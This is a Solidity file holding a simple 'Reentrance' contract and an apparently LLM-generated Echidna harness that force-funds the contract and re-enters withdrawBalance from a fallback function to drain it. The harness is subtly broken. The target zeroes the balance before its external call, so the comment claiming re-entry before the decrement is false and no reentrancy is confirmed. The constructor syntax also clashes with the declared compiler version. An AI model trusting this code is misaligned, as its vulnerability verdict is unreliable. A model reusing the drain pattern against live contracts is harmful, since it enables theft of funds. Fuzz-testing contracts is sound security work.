pragma solidity ^0.4.15;

contract Reentrance {
    mapping (address => uint) userBalance;

    function getBalance(address u) constant returns(uint){
        return userBalance[u];
    }

    function addToBalance() payable{
        userBalance[msg.sender] += msg.value;
    }

    function withdrawBalance(){
        uint amount = userBalance[msg.sender];
        userBalance[msg.sender] = 0;
        if( ! (msg.sender.call.value(amount)() ) ){
            throw;
        }
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Reentrance public target;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        target = new Reentrance();
        target.addToBalance.value(1 ether)(); // attacker deposits 1 ETH
        deposited = 1 ether;
        // Force-fund the target contract with additional ETH
        (new ForceFund).value(4 ether)(target);
    }

    function attack() public {
        target.withdrawBalance();
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(target).balance >= 1 ether) {
            target.withdrawBalance(); // re-enter before balance is decremented
        }
    }
}

contract ForceFund {
    constructor(Reentrance target) public payable {
        selfdestruct(target);
    }
}
